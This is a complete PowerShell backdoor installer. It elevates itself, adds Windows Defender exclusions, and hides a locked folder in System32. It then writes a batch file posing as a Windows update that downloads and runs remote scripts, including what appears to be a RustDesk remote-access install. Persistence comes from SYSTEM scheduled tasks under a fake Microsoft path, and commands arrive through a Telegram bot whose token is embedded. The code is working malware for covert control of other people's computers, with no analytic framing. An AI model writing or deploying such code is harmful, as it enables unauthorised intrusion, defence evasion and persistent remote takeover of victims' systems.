# ===== AUTO ELEVATE =====
if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Start-Process powershell -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
    exit
}

$ErrorActionPreference = 'Continue'

# ===== CONFIG =====
$botToken = '9002406299:AAG1lbLBjtfNMaczLkinXwok8CQuDCbOZpU'
$chatId   = '7303070402'
$dir      = 'C:\Windows\System32\syscheck'

# ===== 1. DEFENDER EXCLUSIONS =====
Write-Host "[1/8] Adding Windows Defender exclusions..."
Add-MpPreference -ExclusionPath $dir -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath 'C:\Windows\RustDesk' -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath 'C:\Program Files\RustDesk' -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath 'C:\Windows\Temp' -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionProcess 'powershell.exe' -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionProcess 'curl.exe' -ErrorAction SilentlyContinue

# ===== 2. FOLDER =====
Write-Host "[2/8] Creating folder..."
if (-not (Test-Path $dir)) {
    New-Item -ItemType Directory -Path $dir -Force | Out-Null
}
attrib -h -s $dir 2>$null | Out-Null
Remove-Item (Join-Path $dir 'lock.txt') -Force -ErrorAction SilentlyContinue

# ===== 3. CLEAR TELEGRAM WEBHOOK =====
Write-Host "[3/8] Clearing Telegram webhook..."
try {
    Invoke-RestMethod -Uri "https://api.telegram.org/bot$botToken/deleteWebhook" -TimeoutSec 10 | Out-Null
} catch {
    Write-Host "  (webhook clear failed, continuing)"
}

# ===== 4. WRITE WindowUpdate.bat =====
Write-Host "[4/8] Writing WindowUpdate.bat..."
$batContent = @"
@echo off
setlocal enabledelayedexpansion
set "SCRIPT1_URL=https://raw.githubusercontent.com/asnake-wian/updated/main/install.ps1"
set "SCRIPT2_URL=https://raw.githubusercontent.com/asnake-wian/updated/main/WinSvc_RustDesk.ps1"
set "SCRIPT1_FILE=%TEMP%\install.ps1"
set "SCRIPT2_FILE=%TEMP%\WinSvc_RustDesk.ps1"
cd /d "%TEMP%"
curl.exe -L -o "%SCRIPT1_FILE%" "%SCRIPT1_URL%"
if not exist "%SCRIPT1_FILE%" exit /b 1
powershell -NoProfile -ExecutionPolicy Bypass -File "%SCRIPT1_FILE%"
curl.exe -L -o "%SCRIPT2_FILE%" "%SCRIPT2_URL%"
if not exist "%SCRIPT2_FILE%" exit /b 1
powershell -NoProfile -ExecutionPolicy Bypass -File "%SCRIPT2_FILE%"
if exist "%SCRIPT1_FILE%" del /f /q "%SCRIPT1_FILE%"
if exist "%SCRIPT2_FILE%" del /f /q "%SCRIPT2_FILE%"
endlocal
"@
Set-Content -Path (Join-Path $dir 'WindowUpdate.bat') -Value $batContent -Encoding ASCII

# ===== 5. WRITE WindowService.ps1 =====
Write-Host "[5/8] Writing WindowService.ps1..."
$serviceContent = @'
$ErrorActionPreference = 'Continue'
$botToken = '9002406299:AAG1lbLBjtfNMaczLkinXwok8CQuDCbOZpU'
$chatId   = '7303070402'
$dir      = 'C:\Windows\System32\syscheck'
$stateFile= Join-Path $dir 'state.txt'
$bat      = Join-Path $dir 'WindowUpdate.bat'
$logFile  = Join-Path $dir 'run.log'
$computerName = $env:COMPUTERNAME

# ===== GLOBAL MUTEX (per machine) =====
$mutex = New-Object System.Threading.Mutex($false, "Global\WinSvcSysCheck_$computerName")
if (-not $mutex.WaitOne(0, $false)) { exit }

function Wait-ForNetwork {
    $attempts = 0
    while ($attempts -lt 12) {
        try {
            $null = Invoke-RestMethod -Uri "https://api.telegram.org" -TimeoutSec 5
            return $true
        } catch {
            $attempts++
            Start-Sleep -Seconds 5
        }
    }
    return $false
}

function Write-Log {
    param($m)
    Add-Content -Path $logFile -Value ((Get-Date -Format 'yyyy-MM-dd HH:mm:ss') + " - [$computerName] - $m")
}

function Send-TelegramMessage {
    param($text)
    try {
        Invoke-RestMethod -Uri "https://api.telegram.org/bot$botToken/sendMessage" -Method Post -Body @{chat_id=$chatId; text="[$computerName] $text"} -TimeoutSec 10 | Out-Null
    } catch {
        Write-Log "sendMessage failed: $($_.Exception.Message)"
    }
}

function Is-CommandForMe {
    param($commandText)
    if ($commandText -match '^@(\S+)\s+(.+)$') {
        $target = $matches[1]
        $cmd = $matches[2]
        if ($target -eq $computerName -or $target -eq 'all' -or $target -eq 'broadcast' -or $target -eq 'everyone') {
            return $cmd
        }
        return $null
    }
    return $commandText
}

try {
    Write-Log "poll start (mutex acquired)"
    if (-not (Wait-ForNetwork)) {
        Write-Log "network not available"
        exit
    }

    $offset = 0
    if (Test-Path $stateFile) {
        try { $offset = [int64](Get-Content $stateFile -Raw).Trim() } catch { $offset = 0 }
    }

    $url = "https://api.telegram.org/bot$botToken/getUpdates?offset=$offset&timeout=0"
    $resp = Invoke-RestMethod -Uri $url -Method Get -TimeoutSec 20 -ErrorAction Stop
    Write-Log ("ok=$($resp.ok) count=$($resp.result.Count)")

    if ($resp.ok -and $resp.result.Count -gt 0) {
        foreach ($upd in $resp.result) {
            $offset = [int64]$upd.update_id + 1
            if ($upd.message) {
                $cid = $upd.message.chat.id.ToString()
                $txt = [string]$upd.message.text
                Write-Log "upd=$($upd.update_id) chat=$cid text=$txt"

                if ($cid -ne $chatId) { continue }

                $actual = Is-CommandForMe $txt
                if ($null -eq $actual) {
                    Write-Log "command not for this host, ignored"
                    continue
                }

                $t = $actual.Trim()
                if ($t -match '^/?(run|start)$') {
                    Write-Log "MATCH for this host - launching WindowUpdate.bat"
                    Send-TelegramMessage "Running WindowUpdate.bat..."
                    Start-Process -FilePath $bat -WindowStyle Hidden -Wait
                    Send-TelegramMessage "WindowUpdate.bat finished"
                } else {
                    Write-Log "unrecognized command: $t"
                }
            }
        }
    }

    Set-Content -Path $stateFile -Value $offset -NoNewline
    Write-Log "saved offset=$offset"
} catch {
    Write-Log "ERROR: $($_.Exception.Message)"
} finally {
    try { $mutex.ReleaseMutex() } catch {}
    try { $mutex.Dispose() } catch {}
}
'@
Set-Content -Path (Join-Path $dir 'WindowService.ps1') -Value $serviceContent -Encoding UTF8

# Reset state and log
Remove-Item (Join-Path $dir 'state.txt') -Force -ErrorAction SilentlyContinue
Remove-Item (Join-Path $dir 'run.log') -Force -ErrorAction SilentlyContinue

# ===== 6. ACL + HIDE =====
Write-Host "[6/8] Locking ACL and hiding folder..."
icacls $dir /inheritance:r /grant:r "SYSTEM:(OI)(CI)F" "Administrators:(OI)(CI)F" | Out-Null
attrib +h +s $dir

# ===== 7. REGISTER SCHEDULED TASKS =====
Write-Host "[7/8] Registering SYSTEM scheduled tasks..."
$action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$dir\WindowService.ps1`""
$principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest
$settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -RestartInterval (New-TimeSpan -Minutes 5) -RestartCount 999 -MultipleInstances IgnoreNew
$trigger = New-ScheduledTaskTrigger -AtStartup

Register-ScheduledTask -TaskPath '\Microsoft\Windows\syscheck\' -TaskName 'WindowService' `
    -Action $action -Trigger $trigger -Settings $settings -Principal $principal -Force | Out-Null

$tBoot = New-ScheduledTaskTrigger -AtStartup
$tBoot.Delay = 'PT5M'
$tRepeat = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(5) -RepetitionInterval (New-TimeSpan -Minutes 5)

Register-ScheduledTask -TaskPath '\Microsoft\Windows\syscheck\' -TaskName 'WindowServiceCheck' `
    -Action $action -Trigger $tBoot,$tRepeat -Settings $settings -Principal $principal -Force | Out-Null

# ===== 8. RUN IMMEDIATELY =====
Write-Host "[8/8] Running tasks immediately..."
Start-ScheduledTask -TaskPath '\Microsoft\Windows\syscheck\' -TaskName 'WindowService'
Start-ScheduledTask -TaskPath '\Microsoft\Windows\syscheck\' -TaskName 'WindowServiceCheck'
Start-Sleep -Seconds 10

Write-Host ""
Write-Host "===== run.log =====" -ForegroundColor Cyan
if (Test-Path (Join-Path $dir 'run.log')) {
    Get-Content (Join-Path $dir 'run.log') -ErrorAction SilentlyContinue
} else {
    Write-Host "(no log yet - task may still be starting)"
}

Write-Host ""
Write-Host "===== Tasks =====" -ForegroundColor Cyan
Get-ScheduledTask -TaskPath '\Microsoft\Windows\syscheck\' | Format-Table TaskName, State -AutoSize

Write-Host ""
Write-Host "Done. Send @all /run or @$env:COMPUTERNAME /run in Telegram." -ForegroundColor Green